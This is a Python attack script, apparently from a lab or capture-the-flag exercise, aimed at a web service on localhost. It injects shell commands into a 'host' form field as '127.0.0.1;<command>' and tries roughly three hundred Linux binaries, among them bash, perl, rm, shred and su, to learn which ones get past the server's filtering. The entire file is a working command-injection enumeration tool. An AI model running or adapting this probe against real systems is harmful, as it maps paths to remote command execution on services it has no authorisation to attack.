#!/usr/bin/env python3
import requests

url = "http://localhost:11102/"

binaries = [
    "[", "ab", "apt", "apt-cache", "apt-cdrom", "apt-config", "apt-get", "apt-mark",
    "arch", "autoconf", "autoheader", "autom4te", "autoreconf", "autoscan", "autoupdate",
    "b2sum", "base32", "base64", "basename", "basenc", "bash", "bashbug",
    "bzdiff", "bzexe", "bzgrep", "bzip2", "bzip2recover", "bzmore",
    "c_rehash", "cat", "chage", "chcon", "checkgid", "chfn", "chgrp", "chmod", 
    "choom", "chown", "chrt", "chsh", "cksum", "clear", "clear_console", "cmp", 
    "comm", "corelist", "cp", "cpan", "csplit", "cut", "dash", "date", "dd",
    "deb-systemd-helper", "deb-systemd-invoke", "debconf", "debconf-apt-progress",
    "debconf-communicate", "debconf-copydb", "debconf-escape", "debconf-set-selections",
    "debconf-show", "df", "diff", "diff3", "dir", "dircolors", "dirname", "dmesg",
    "dpkg", "dpkg-architecture", "dpkg-buildapi", "dpkg-buildflags", "dpkg-buildpackage",
    "dpkg-buildtree", "dpkg-checkbuilddeps", "dpkg-deb", "dpkg-distaddfile",
    "dpkg-divert", "dpkg-genbuildinfo", "dpkg-genchanges", "dpkg-gencontrol",
    "dpkg-gensymbols", "dpkg-maintscript-helper", "dpkg-mergechangelogs", "dpkg-name",
    "dpkg-parsechangelog", "dpkg-query", "dpkg-realpath", "dpkg-scanpackages",
    "dpkg-scansources", "dpkg-shlibdeps", "dpkg-source", "dpkg-split",
    "dpkg-statoverride", "dpkg-trigger", "dpkg-vendor", "du", "echo",
    "enc2xs", "encguess", "env", "expand", "expiry", "expr", "factor", "fallocate",
    "false", "fcgistarter", "file", "find", "findmnt", "flock", "fmt", "fold", "free",
    "gencat", "getconf", "getent", "getopt", "gpasswd", "gprofng", "gprofng-archive",
    "gprofng-collect-app", "gprofng-display-html", "gprofng-display-src",
    "gprofng-display-text", "grep", "groups", "gunzip", "gzexe", "gzip",
    "h2ph", "h2xs", "hardlink", "head", "hostid", "hostname", "htcacheclean",
    "htdbm", "htdigest", "htpasswd", "iconv", "id", "ifnames", "infocmp",
    "install", "instmodsh", "ionice", "ipcmk", "ipcrm", "ipcs", "ischroot",
    "join", "json_pp", "kill", "ldd", "libnetcfg", "link", "ln", "locale",
    "localedef", "logger", "login", "logname", "logresolve", "ls", "lsblk",
    "lscpu", "lsipc", "lslocks", "lslogins", "lsmem", "lsns", "lzmainfo",
    "m4", "make", "make-first-existing-target", "mawk", "mcookie", "md5sum",
    "mkdir", "mkfifo", "mknod", "mktemp", "more", "mount", "mountpoint", "mv",
    "namei", "newgrp", "nice", "nl", "nohup", "nproc", "nsenter", "numfmt",
    "od", "openssl", "partx", "passwd", "paste", "patch", "pathchk", "perl",
    "perl5.40-x86_64-linux-gnu", "perl5.40.1", "perlbug", "perldoc", "perlivp",
    "perlthanks", "pgrep", "piconv", "pidwait", "ping", "pinky", "pkgconf",
    "pl2pm", "pldd", "pmap", "pod2html", "pod2man", "pod2text", "pod2usage",
    "podchecker", "pr", "printenv", "printf", "prlimit", "prove", "ps", "ptar",
    "ptardiff", "ptargrep", "ptx", "pwd", "pwdx", "re2c", "re2d", "re2go",
    "re2hs", "re2js", "re2ocaml", "re2py", "re2rust", "re2v", "re2zig",
    "readlink", "realpath", "rename.ul", "renice", "rev", "rgrep", "rm", "rmdir",
    "rotatelogs", "rpcgen", "run-parts", "runcon", "savelog", "script",
    "scriptlive", "scriptreplay", "sdiff", "sed", "seq", "setarch", "setpriv",
    "setsid", "setterm", "sha1sum", "sha224sum", "sha256sum", "sha384sum",
    "sha512sum", "shasum", "shred", "shuf", "skill", "slabtop", "sleep", "sort",
    "splain", "split", "sqv", "stat", "stdbuf", "streamzip", "stty", "su", "sum",
    "sync", "tabs", "tac", "tail", "tar", "taskset", "tee", "tempfile", "test",
    "tic", "timeout", "tload", "toe", "top", "touch", "tput", "tr", "true",
    "truncate", "tset", "tsort", "tty", "tzselect", "uclampset", "umount",
    "uname", "unexpand", "uniq", "unlink", "unshare", "update-alternatives",
    "uptime", "users", "vdir", "vmstat", "w", "wall", "watch", "wc", "wdctl",
    "whereis", "which.debianutils", "who", "whoami", "xargs", "xsubpp", "xz",
    "xzdiff", "xzgrep", "xzless", "xzmore", "yes", "zdump", "zforce", "zgrep",
    "zipdetails", "zless", "zmore", "znew"
]

def test_command(cmd):
    """Test if a command executes successfully"""
    data = {"host": f"127.0.0.1;{cmd}"}
    for _ in range(3):
        try:
            response = requests.post(url, data=data, timeout=5)
            if response.status_code == 200:
                return True
        except:
            pass
    return False

def test_commands(commands):

    working_commands = []
    
    for cmd in commands:
        if test_command(cmd):
            print(f"{cmd} - works")
            working_commands.append(cmd)
            
    return working_commands

def main():
    all_working = []

    working = test_commands(binaries)
    all_working.extend(working)
      
    for cmd in sorted(all_working):
        print(f"{cmd}")
    

    

if __name__ == "__main__":
    main()